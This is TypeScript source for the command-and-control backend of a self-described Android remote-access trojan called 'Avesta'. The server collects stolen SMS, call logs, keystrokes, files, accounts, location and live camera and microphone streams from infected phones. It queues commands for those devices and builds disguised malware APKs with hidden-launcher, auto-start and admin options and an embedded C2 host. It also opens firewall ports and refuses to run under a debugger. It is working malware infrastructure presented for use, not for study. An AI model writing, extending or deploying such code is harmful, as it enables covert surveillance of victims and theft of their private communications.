// Avesta Android RAT — local backend bridge
// A small HTTP + WebSocket server that exposes the panel capabilities.
// It runs on 127.0.0.1:7744 and serves the React UI.

import http, { IncomingMessage, ServerResponse } from "http";
import https from "https";
import { WebSocketServer } from "ws";
import { spawnSync } from "child_process";
import dgram from "dgram";
import { appendFileSync } from "fs";
import { existsSync, mkdirSync, copyFileSync, readFileSync, writeFileSync, rmSync } from "fs";
import { join, dirname } from "path";
import { realBuild, type BuildTemplateOpts, type BuildServerConfig } from "./buildApk";
import { BUILD_TEMPLATES, getTemplate } from "./templates";
import { ensureTlsMaterial } from "./tls";
import {
  generateSessionKey,
  sha256Hex,
  timingSafeEqualHex,
} from "./security";
import {
  x25519KeyPair,
  computeShared,
  deriveSessionKeys,
  open,
} from "./transport";
import { createHash, randomBytes } from "crypto";

const HOST = "127.0.0.1";
const URLBASE = `http://${HOST}`;

// ---- stage 5: anti-debug guard (refuse to run under an inspector) ----
if (/\-\-inspect/.test(process.argv.join(" ")) || /\-\-inspect/.test(process.env.NODE_OPTIONS || "")) {
  console.error("[Avesta backend] refusing to start under --inspect (anti-debug)");
  process.exit(1);
}
process.on("unhandledRejection", (r) => console.error("[Avesta backend] unhandledRejection", r));
process.on("uncaughtException", (e) => console.error("[Avesta backend] uncaughtException", e));

// ---- v2 secure sessions (X25519 + AES-GCM + HMAC) ----
interface V2Session { enc: Buffer; mac: Buffer; createdAt: number; }
const v2Sessions = new Map<string, V2Session>();
const V2_TTL_MS = 60 * 60 * 1000; // 1 hour
const MAX_V2_SESSIONS = 1000; // N-03: cap session map size

function pruneV2Sessions(): void {
  const nowT = Date.now();
  for (const [sid, sess] of v2Sessions.entries()) {
    if (nowT - sess.createdAt > V2_TTL_MS) v2Sessions.delete(sid);
  }
  // evict oldest if over cap
  if (v2Sessions.size > MAX_V2_SESSIONS) {
    const over = v2Sessions.size - MAX_V2_SESSIONS;
    let i = 0;
    for (const [sid] of v2Sessions.entries()) {
      v2Sessions.delete(sid);
      if (++i >= over) break;
    }
  }
}

// ---------- state ----------
interface Device { id: string; imei: string; model: string; android: string; country: string; ip: string; online: boolean; since: string; battery: number; storage: string; }
interface Sms { id: string; deviceId: string; number: string; body: string; date: string; type: "inbox" | "sent"; }
interface Call { id: string; deviceId: string; number: string; name: string; date: string; type: string; duration: string; }
interface FileEntry { id: string; deviceId: string; name: string; path: string; size: string; modified: string; kind: "folder" | "file"; }
interface Keylog { id: string; deviceId: string; text: string; app: string; at: string; }
interface Build { id: string; name: string; icon: string; port: string; status: string; builds: number; error?: string; }
interface Settings { serverPort: number; authPassword: string; https: boolean; autoStart: boolean; notifications: boolean; theme: string; ip: string; mode: string; }

let devices: Device[] = [];

let sms: Sms[] = [];

let calls: Call[] = [];

let files: FileEntry[] = [];

let keylogs: Keylog[] = [];

let builds: Build[] = [];

let settings: Settings = { serverPort: 7744, authPassword: "0123456789", https: false, autoStart: true, notifications: true, theme: "violet", ip: "", mode: "tcp" };

let commands: Record<string, unknown>[] = [];
let results: Record<string, unknown>[] = [];
let activity: Record<string, unknown>[] = [];
let frames: Record<string, unknown>[] = [];
let apps: Record<string, unknown>[] = [];
let chat: Record<string, unknown>[] = [];
let terminal: Record<string, unknown>[] = [];
let location: Record<string, unknown>[] = [];
let accounts: Record<string, unknown>[] = [];
let downloads: Record<string, unknown>[] = [];
let notepad: Record<string, unknown>[] = [];
let deviceSettings: Record<string, unknown>[] = [];
let payloadDir = "";
let audioSession: { path: string; size: number } | null = null;
let systemInfo: Record<string, unknown>[] = [];
let eventLog: Record<string, unknown>[] = [];
let callRecords: Record<string, unknown>[] = [];

payloadDir = locatePayloadDir();
const ENABLE_TLS = process.env.AVESTA_TLS !== "0"; // TLS by default (F-35)
const tlsCreds = ENABLE_TLS ? ensureTlsMaterial(payloadDir) : null;

// process-level safety net: never take the whole panel down on a stray error
process.on("uncaughtException", (e) => console.error("[Avesta backend] uncaughtException", e));
process.on("unhandledRejection", (r) => console.error("[Avesta backend] unhandledRejection", r));

function locatePayloadDir(): string {
  let dir = process.cwd();
  for (let i = 0; i < 6; i++) {
    const cand = join(dir, "Resources", "Imports", "Payload", "stub.apk");
    if (existsSync(cand)) return dirname(cand);
    dir = dirname(dir);
  }
  return "";
}

function loadHistory() {
  try {
    if (!payloadDir) return;
    const h = join(payloadDir, "Avesta_Builds", "history.json");
    if (existsSync(h)) {
      const arr = JSON.parse(readFileSync(h, "utf8"));
      if (Array.isArray(arr)) {
        // any job left "building" from a prior crashed run is reported as interrupted
        for (const x of arr) {
          if (x && x.status === "building") {
            x.status = "error";
            x.error = "interrupted (process restarted)";
          }
        }
        builds = arr;
      }
    }
  } catch { /* ignore */ }
}

function saveHistory() {
  try {
    if (!payloadDir) return;
    const outDir = join(payloadDir, "Avesta_Builds");
    mkdirSync(outDir, { recursive: true });
    writeFileSync(join(outDir, "history.json"), JSON.stringify(builds, null, 2));
  } catch { /* ignore */ }
}

// Run a real APK build and report truthful status (never a fake success).
function finishBuild(job: Build, iconPath: string | undefined, opts: { hidable: boolean; autoStart: boolean; admin: boolean; template?: BuildTemplateOpts; serverConfig?: BuildServerConfig }) {
  let result;
  try {
    result = realBuild(job.name, iconPath, payloadDir, opts);
  } catch (e) {
    result = { ok: false, stage: "internal", error: String(e && (e as Error).message) };
  }
  if (result.ok && result.outputPath) {
    job.status = "done";
    job.builds += 1;
    (job as any).outputPath = result.outputPath;
    delete (job as any).error;
  } else {
    job.status = "error";
    job.error = `${result.stage || "build"}: ${result.error || "unknown error"}`;
    delete (job as any).outputPath;
  }
  saveHistory();
}

// ---------- helpers ----------
let seq = 100;
const now = () => new Date().toLocaleString("fa-IR");

// ---------------------------------------------------------------------------
// Session security: every launch mints fresh, unpredictable credentials.
// The token is stored ONLY as a SHA-256 hash; the symmetric key is a random
// 32-byte value used exclusively for AES-256-GCM (authenticated).
// ---------------------------------------------------------------------------

const SESSION_KEY = generateSessionKey();

// Vault: mint a token, store only its hash.
const AUTH_TOKEN = require("crypto").randomBytes(32).toString("hex");
const AUTH_TOKEN_HASH = sha256Hex(AUTH_TOKEN);

function authorized(req: IncomingMessage): boolean {
  const h = req.headers["x-avesta-token"];
  return typeof h === "string" && timingSafeEqualHex(sha256Hex(h), AUTH_TOKEN_HASH);
}

// Rate limiter: per-IP sliding window, 90 req/10s burst cap.
const ipHits = new Map<string, { count: number; resetAt: number }>();
function rateLimited(ip: string): boolean {
  const nowT = Date.now();
  const rec = ipHits.get(ip);
  if (!rec || nowT > rec.resetAt) {
    ipHits.set(ip, { count: 1, resetAt: nowT + 10_000 });
    return false;
  }
  rec.count += 1;
  return rec.count > 90;
}

const publicEndpoints = new Set(["/api/health", "/api/auth"]);

// Closed CORS: reflect only our own renderer origins.
const ALLOWED_ORIGINS = new Set([
  "http://localhost:5173",
  "http://127.0.0.1:5173",
  "null", // packaged build (file:// origin serializes to "null")
]);

function corsOrigin(req?: IncomingMessage): string | undefined {
  if (!req) return undefined;
  const o = (req.headers.origin ?? req.headers.referer ?? "") as string;
  if (!o) return undefined;
  if (o.startsWith("file://")) return o;
  if (ALLOWED_ORIGINS.has(o)) return o;
  return undefined;
}

function json(res: ServerResponse, status: number, data: unknown) {
  const headers: Record<string, string> = {
    "Content-Type": "application/json; charset=utf-8",
    "Cache-Control": "no-store",
    "X-Content-Type-Options": "nosniff",
    "X-Frame-Options": "DENY",
    "Content-Security-Policy": "default-src 'none'",
    "Access-Control-Allow-Methods": "GET,POST,PUT,DELETE,OPTIONS",
    "Access-Control-Allow-Headers": "Content-Type, X-Avesta-Token",
  };
  const origin = corsOrigin((res as any).req);
  if (origin) headers["Access-Control-Allow-Origin"] = origin;
  res.writeHead(status, headers);
  res.end(JSON.stringify(data));
}

function readBody(req: IncomingMessage): Promise<any> {
  return new Promise((resolve, reject) => {
    let body = "";
    let len = 0;
    const MAX_BODY = 1024 * 1024; // 1 MiB cap (N-04)
    req.on("data", (c: Buffer) => {
      len += c.length;
      if (len > MAX_BODY) { req.destroy(new Error("body too large")); return; }
      body += c.toString();
    });
    req.on("end", () => {
      try {
        resolve(body ? JSON.parse(body) : {});
      } catch {
        resolve({});
      }
    });
    req.on("error", reject);
  });
}

function readRaw(req: IncomingMessage): Promise<Buffer> {
  return new Promise((resolve, reject) => {
    const chunks: Buffer[] = [];
    let len = 0;
    const MAX_BODY = 1024 * 1024; // 1 MiB cap (N-04)
    req.on("data", (c: Buffer) => {
      len += c.length;
      if (len > MAX_BODY) { req.destroy(new Error("body too large")); return; }
      chunks.push(c);
    });
    req.on("end", () => resolve(Buffer.concat(chunks)));
    req.on("error", reject);
  });
}

// ---------- routes ----------
const handler = async (req: IncomingMessage, res: ServerResponse) => {
  const url = new URL(req.url || "/", URLBASE);
  const path = url.pathname;
  const method = req.method || "GET";

  const clientIp = req.socket.remoteAddress || "loopback";
  if (rateLimited(clientIp)) return json(res, 429, { error: "too many requests" });

  if (method === "OPTIONS") return json(res, 204, {});

  // ---- v2 secure transport (X25519 handshake + sealed envelope) ----
  if (path === "/api/v2/handshake") {
    if (method !== "POST") return json(res, 405, { error: "method not allowed" });
    pruneV2Sessions(); // N-03: TTL + size cap cleanup
    const b = await readBody(req);
    const clientPubB64 = typeof b?.pub === "string" ? b.pub : "";
    if (!clientPubB64) return json(res, 400, { error: "missing client public key" });
    try {
      const clientPub = Buffer.from(clientPubB64, "base64");
      const serverKp = x25519KeyPair();
      const shared = computeShared(serverKp.priv, clientPub);
      const salt = createHash("sha256").update(serverKp.pub).update(clientPub).digest();
      const keys = deriveSessionKeys(shared, salt);
      const sid = randomBytes(16).toString("base64url");
      v2Sessions.set(sid, { ...keys, createdAt: Date.now() });
      return json(res, 200, {
        session: sid,
        pub: serverKp.pub.toString("base64"),
        expiresIn: V2_TTL_MS,
      });
    } catch {
      return json(res, 400, { error: "handshake failed" });
    }
  }

  if (path.startsWith("/api/v2/")) {
    const sid = req.headers["x-avesta-session"];
    const sess = typeof sid === "string" ? v2Sessions.get(sid) : undefined;
    if (!sess || Date.now() - sess.createdAt > V2_TTL_MS) {
      return json(res, 401, { error: "session expired or missing" });
    }
    const raw = await readRaw(req);
    let env: any;
    try { env = JSON.parse(raw.toString("utf8")); } catch { return json(res, 400, { error: "bad envelope" }); }
    let payload: any;
    try { payload = open(sess.mac, sess.enc, env?.s, env?.m); }
    catch { return json(res, 401, { error: "integrity check failed" }); }

    if (path === "/api/v2/echo") {
      return json(res, 200, { echo: payload });
    }
    if (path === "/api/v2/stat") {
      return json(res, 200, { ageMs: Date.now() - sess.createdAt, echo: payload });
    }
    return json(res, 404, { error: "unknown v2 endpoint" });
  }

  if (path === "/api/health") return json(res, 200, { ok: true });
  if (path === "/api/auth") return json(res, 200, { ok: true, app: "avesta-bridge" });
  if (path === "/api/templates") return json(res, 200, BUILD_TEMPLATES);
  if (!publicEndpoints.has(path) && !authorized(req)) {
    return json(res, 401, { error: "unauthorized" });
  }

  try {
    if (!path.startsWith("/api/")) return json(res, 404, { error: "not found" });
    const raw = path.replace("/api/", "");
    const seg = raw.split("/")[0];
    const isPush = raw.endsWith("/push");
    const q = url.searchParams;

    switch (seg) {
      case "devices":
        if (method === "POST") {
          const b = await readBody(req);
          const arr = Array.isArray(b) ? b : b.devices;
          if (Array.isArray(arr)) devices = arr;
          return json(res, 200, devices);
        }
        return json(res, 200, devices);
      case "sms":
        if (method === "POST") {
          const b = await readBody(req);
          if (isPush) {
            const arr = Array.isArray(b) ? b : [b];
            for (const it of arr) sms.unshift({ id: `s${seq++}`, type: "inbox", ...it });
            sms = sms.slice(0, 300);
            pushEvent("sms", { count: arr.length });
            return json(res, 200, sms);
          }
          const m: Sms = { id: `s${seq++}`, deviceId: b.deviceId || "d1", number: b.number || "", body: b.body || "", date: now(), type: "sent" };
          sms.unshift(m);
          return json(res, 200, m);
        }
        return json(res, 200, q.get("deviceId") ? sms.filter((s) => s.deviceId === q.get("deviceId")) : sms);
      case "calls":
        if (method === "POST" && isPush) {
          const b = await readBody(req);
          const arr = Array.isArray(b) ? b : [b];
          for (const it of arr) calls.unshift({ id: `c${seq++}`, ...it });
          calls = calls.slice(0, 300);
          pushEvent("calls", { count: arr.length });
          return json(res, 200, calls);
        }
        return json(res, 200, q.get("deviceId") ? calls.filter((c) => c.deviceId === q.get("deviceId")) : calls);
      case "files":
        if (method === "POST") {
          const b = await readBody(req);
          if (isPush) {
            const arr = Array.isArray(b) ? b : [b];
            for (const it of arr) files.unshift({ id: `f${seq++}`, ...it });
            files = files.slice(0, 500);
            pushEvent("files", { count: arr.length });
            return json(res, 200, files);
          }
          const f: FileEntry = { id: `f${seq++}`, deviceId: b.deviceId || "d1", name: b.name || "new_folder", path: `/storage/emulated/0/${b.name || "new_folder"}`, size: "—", modified: now(), kind: "folder" };
          files.unshift(f);
          return json(res, 200, f);
        }
        return json(res, 200, q.get("deviceId") ? files.filter((f) => f.deviceId === q.get("deviceId")) : files);
      case "keylogger":
        if (method === "POST" && isPush) {
          const b = await readBody(req);
          const arr = Array.isArray(b) ? b : [b];
          for (const it of arr) keylogs.unshift({ id: `k${seq++}`, ...it });
          keylogs = keylogs.slice(0, 300);
          pushEvent("keylog", { count: arr.length });
          return json(res, 200, keylogs);
        }
        return json(res, 200, q.get("deviceId") ? keylogs.filter((k) => k.deviceId === q.get("deviceId")) : keylogs);
      case "build":
        if (method === "DELETE") {
          const b = await readBody(req);
          const id = typeof b?.id === "string" ? b.id : (q.get("id") ?? "");
          const idx = builds.findIndex((x) => x.id === id);
          if (idx >= 0) {
            const removed = builds.splice(idx, 1)[0];
            const outPath = (removed as any).outputPath;
            if (typeof outPath === "string" && existsSync(outPath)) {
              try { rmSync(outPath, { force: true }); } catch { /* ignore */ }
            }
            saveHistory();
          }
          return json(res, 200, builds);
        }
        if (method === "POST") {
          const b = await readBody(req);
          if (b.name) {
            const cleanName = String(b.name)
              .replace(/[\\/]/g, "")
              .replace(/\.{2,}/g, "_")
              .replace(/[^A-Za-z0-9_ -]/g, "")
              .trim()
              .slice(0, 64) || "apk";
            const job = Object.assign({} as Build, {
              id: `b${seq++}`,
              name: cleanName,
              icon: String(b.icon || "A"),
              port: String(b.port || settings.serverPort || 7744),
              status: "building",
              builds: 0,
            }) as Build & Record<string, unknown>;
            job.host = typeof b.host === "string" && b.host.trim() ? b.host.trim() : (settings.ip || "");
            job.mode = settings.mode || "tcp";
            job.iconFile = typeof b.icon === "string" && b.icon ? b.icon : undefined;
            job.hidable = b.hidable === true;
            job.autoStart = b.autoStart === true;
            job.admin = b.admin === true;
            job.templateId = typeof b.template === "string" ? b.template : undefined;
            builds.unshift(job);
            commands.push({
              id: `cmd${seq++}`,
              at: now(),
              deviceId: "server",
              action: "build-apk",
              payload: { name: job.name, port: job.port, icon: job.icon, host: job.host, mode: job.mode },
            });
            saveHistory();
            const tpl = getTemplate(job.templateId as string | undefined);
            const opts = {
              hidable: !!job.hidable,
              autoStart: !!job.autoStart,
              admin: !!job.admin,
              template: tpl ? { label: tpl.label, alias: tpl.alias, hideLauncher: tpl.hideLauncher, cleartext: tpl.cleartext } : undefined,
              serverConfig: { host: String(job.host || ""), port: job.port, mode: String(job.mode || "tcp") },
            };
            setTimeout(() => finishBuild(job, job.iconFile as string | undefined, opts), 30);
            return json(res, 200, builds);
          }
          const job2 = builds.find((x) => x.id === b.id);
          if (job2) {
            job2.status = "building";
            delete (job2 as any).error;
            (job2 as any).outputPath = undefined;
            saveHistory();
            const tpl2 = getTemplate((job2 as any).templateId as string | undefined);
            const opts2 = {
              hidable: (job2 as any).hidable === true,
              autoStart: (job2 as any).autoStart === true,
              admin: (job2 as any).admin === true,
              template: tpl2 ? { label: tpl2.label, alias: tpl2.alias, hideLauncher: tpl2.hideLauncher, cleartext: tpl2.cleartext } : undefined,
              serverConfig: { host: String((job2 as any).host || ""), port: job2.port, mode: (job2 as any).mode || "tcp" },
            };
            setTimeout(() => finishBuild(job2, (job2 as any).iconFile as string | undefined, opts2), 30);
          }
          return json(res, 200, builds);
        }
        return json(res, 200, builds);
      case "payload-dir": {
        // diagnostics: exact payload dir string (used for bootstrap key derivation)
        return json(res, 200, { dir: payloadDir });
      }
      case "lan-ip": {
        // detect this machine's LAN IPv4 (for LAN/Lab client connections)
        const r = spawnSync("powershell", ["-NoProfile", "-Command",
          "(Get-NetIPAddress -AddressFamily IPv4 | Where-Object { $_.IPAddress -notlike '127.*' -and $_.IPAddress -notlike '169.254.*' } | Select-Object -First 1).IPAddress"
        ], { encoding: "utf8", windowsHide: true, timeout: 15000 });
        const ip = String(r.stdout || "").trim();
        return json(res, 200, { ip: ip || "" });
      }
      case "settings":
        if (method === "POST") {
          const b = await readBody(req);
          settings = { ...settings, ...b };
          return json(res, 200, settings);
        }
        return json(res, 200, settings);
      case "broadcast":
        if (method === "POST") {
          const b = await readBody(req);
          commands.push({ id: `cmd${seq++}`, at: now(), deviceId: "*", action: "broadcast", payload: b.cmd ?? "vibrate" });
          return json(res, 200, { ok: true });
        }
        return json(res, 200, { ok: false });
      case "commands":
        if (method === "POST" && path.endsWith("/result")) {
          const b = await readBody(req);
          results.unshift({ id: `r${seq++}`, ...b });
          results = results.slice(0, 50);
          if (b.action === "build-apk" && b.outputPath) {
            const job = builds[0]; // most recent build
            if (job) {
              job.status = "done";
              (job as any).outputPath = b.outputPath;
              saveHistory();
            }
          }
          return json(res, 200, { ok: true });
        }
        if (method === "GET" && path.endsWith("/results")) {
          return json(res, 200, results);
        }
        if (method === "POST") {
          const b = await readBody(req);
          commands.push({ id: `cmd${seq++}`, at: now(), ...b });
          return json(res, 200, { ok: true });
        }
        {
          const drained = commands;
          commands = [];
          return json(res, 200, drained);
        }
      case "activity":
        if (method === "POST" && path.endsWith("/push")) {
          const b = await readBody(req);
          if (Array.isArray(b)) {
            for (const e of b) activity.unshift({ id: `a${seq++}`, ...e });
            activity = activity.slice(0, 80);
          }
          return json(res, 200, activity);
        }
        return json(res, 200, activity);
      case "frames":
        if (method === "POST" && path.endsWith("/push")) {
          const b = await readBody(req);
          if (Array.isArray(b)) {
            frames.unshift({ id: `f${seq++}`, at: now(), args: b });
            frames = frames.slice(0, 120);
          }
          return json(res, 200, frames);
        }
        return json(res, 200, frames);
      case "open-port":
        if (method === "POST") {
          const b = await readBody(req);
          const port = String(b.port || settings.serverPort);
          const r = spawnSync("netsh", ["advfirewall", "firewall", "add", "rule", `name=Avesta_${port}`, "dir=in", "action=allow", "protocol=TCP", `localport=${port}`], { encoding: "utf8" });
          const out = String(r.stdout || r.stderr || "");
          const ok = r.status === 0 || /ok/i.test(out);
          return json(res, 200, { ok, out });
        }
        return json(res, 200, { ok: false });
      case "media":
        if (method === "POST" && path.endsWith("/stream")) {
          const raw = await readRaw(req);
          const kind = q.get("kind") || "camera";
          const deviceId = q.get("deviceId") || "d1";
          broadcastFrame(kind, deviceId, raw);
          if (kind === "mic" && payloadDir) {
            try {
              if (!audioSession) {
                const dir = join(payloadDir, "Avesta_Builds");
                mkdirSync(dir, { recursive: true });
                const p = join(dir, `rec_${Date.now()}.raw`);
                audioSession = { path: p, size: 0 };
              }
              appendFileSync(audioSession.path, raw);
              audioSession.size += raw.length;
            } catch { /* ignore */ }
          }
          return json(res, 200, { ok: true, bytes: raw.length });
        }
        if (method === "POST" && path.endsWith("/stop-audio")) {
          const rec = audioSession;
          audioSession = null;
          if (rec && rec.size > 0) {
            return json(res, 200, { ok: true, path: rec.path, bytes: rec.size });
          }
          return json(res, 200, { ok: false });
        }
        return json(res, 200, { ok: false });
      case "systeminfo": {
        if (method === "POST") {
          const b = await readBody(req);
          const arr = Array.isArray(b) ? b : [b];
          for (const it of arr) systemInfo.unshift({ id: `si${seq++}`, ...it });
          return json(res, 200, systemInfo);
        }
        return json(res, 200, systemInfo);
      }
      case "apps":
      case "chat":
      case "terminal":
      case "location":
      case "accounts":
      case "downloads":
      case "notepad":
      case "settings-device": {
        const list: any[] =
          seg === "apps" ? apps :
          seg === "chat" ? chat :
          seg === "terminal" ? terminal :
          seg === "location" ? location :
          seg === "accounts" ? accounts :
          seg === "notepad" ? notepad :
          seg === "settings-device" ? deviceSettings :
          downloads;
        if (method === "POST") {
          const b = await readBody(req);
          const arr = Array.isArray(b) ? b : [b];
          for (const it of arr) list.unshift({ id: `${seg[0]}${seq++}`, ...it });
          return json(res, 200, list);
        }
        return json(res, 200, list);
      }
      case "events":
        return json(res, 200, eventLog);
      case "callrecords":
        if (method === "POST") {
          const b = await readBody(req);
          const arr = Array.isArray(b) ? b : [b];
          for (const it of arr) callRecords.unshift({ id: `cr${seq++}`, ...it });
          callRecords = callRecords.slice(0, 500);
          pushEvent("callrecord", { count: arr.length });
          return json(res, 200, callRecords);
        }
        return json(res, 200, callRecords);
      default:
        return json(res, 404, { error: "unknown endpoint" });
    }
  } catch (err: any) {
    return json(res, 500, { error: String(err && err.message) });
  }
};

const server: http.Server = tlsCreds
  ? (https.createServer(
      { key: tlsCreds.key, cert: tlsCreds.cert, minVersion: "TLSv1.2" },
      handler
    ) as unknown as http.Server)
  : http.createServer(handler);

// ---------- websocket (live feed + media frames) ----------
const wss = new WebSocketServer({ server });
const wsClients = new Set<import("ws").WebSocket>();

wss.on("connection", (ws, req) => {
  const u = new URL(req.url || "/", URLBASE);
  const tok = u.searchParams.get("token") || "";
  if (!tok || !timingSafeEqualHex(sha256Hex(tok), AUTH_TOKEN_HASH)) {
    ws.close(4001, "unauthorized");
    return;
  }
  wsClients.add(ws);
  ws.send(JSON.stringify({ type: "hello", app: "Avesta Android RAT" }));
  ws.on("close", () => wsClients.delete(ws));
  ws.on("error", () => wsClients.delete(ws));
});

function broadcastFrame(kind: string, deviceId: string, data: Buffer) {
  const meta = JSON.stringify({ type: "frame-meta", kind, deviceId, size: data.length });
  for (const c of wsClients) {
    try {
      c.send(meta);
      c.send(data);
    } catch {
      /* ignore */
    }
  }
}

// Live push: wake the UI up instantly instead of waiting for the polling tick.
function pushEvent(kind: string, data: unknown) {
  eventLog.unshift({ kind, data, at: Date.now() });
  eventLog = eventLog.slice(0, 100);
  const msg = JSON.stringify({ type: "data-updated", kind, at: Date.now() });
  for (const c of wsClients) {
    try { c.send(msg); } catch { /* ignore */ }
  }
}

loadHistory();

// persist the bridge identity so the Electron shell can discover port + token
function writeRuntime(port: number) {
  const file = process.env.AVESTA_RUNTIME_FILE;
  const info = {
    port,
    httpUrl: `${tlsCreds ? "https" : "http"}://${HOST}:${port}`,
    wsUrl: `${tlsCreds ? "wss" : "ws"}://${HOST}:${port}`,
    token: AUTH_TOKEN,
    nonce: require("crypto").randomBytes(8).toString("hex"),
    issuedAt: Date.now(),
    tag: "avesta-bridge-v1",
  };
  if (!file) {
    console.log("[Avesta backend] AVESTA_RUNTIME_FILE not set (running standalone)");
    return;
  }
  try {
    mkdirSync(dirname(file), { recursive: true });
    writeFileSync(file, JSON.stringify(info), { mode: 0o600 });
  } catch (e) {
    console.error("[Avesta backend] failed to write runtime", e);
  }
}

server.listen(0, HOST, () => {
  const addr = server.address();
  const bound = typeof addr === "object" && addr ? addr.port : 7744;
  writeRuntime(bound);
  console.log(`[Avesta backend] listening on http://${HOST}:${bound} (hash ${AUTH_TOKEN_HASH.slice(0, 8)}…)`);
});

// UDP audio listener (mirrors the Java audio relay) — authenticated only (F-10).
const udpPort = Number(process.env.AVESTA_UDP_PORT || 1024);
const udp = dgram.createSocket("udp4");
udp.on("message", (msg, rinfo) => {
  // Require a valid auth token prefix: "AVESTA_TOKEN:<hex>" (F-10).
  const text = msg.toString("utf8").trim();
  const prefix = "AVESTA_TOKEN:";
  if (!text.startsWith(prefix)) return;
  const tok = text.slice(prefix.length);
  if (!timingSafeEqualHex(sha256Hex(tok), AUTH_TOKEN_HASH)) return;
  const payload = msg.subarray(prefix.length + tok.length);
  // broadcast audio bytes to ws clients (kind = audio)
  const meta = JSON.stringify({ type: "frame-meta", kind: "audio", size: payload.length });
  for (const c of wsClients) {
    try { c.send(meta); c.send(payload); } catch { /* ignore */ }
  }
});
udp.on("error", () => { /* ignore */ });
try { udp.bind(udpPort); console.log(`[Avesta backend] UDP audio listening on ${udpPort}`); } catch { /* ignore */ }
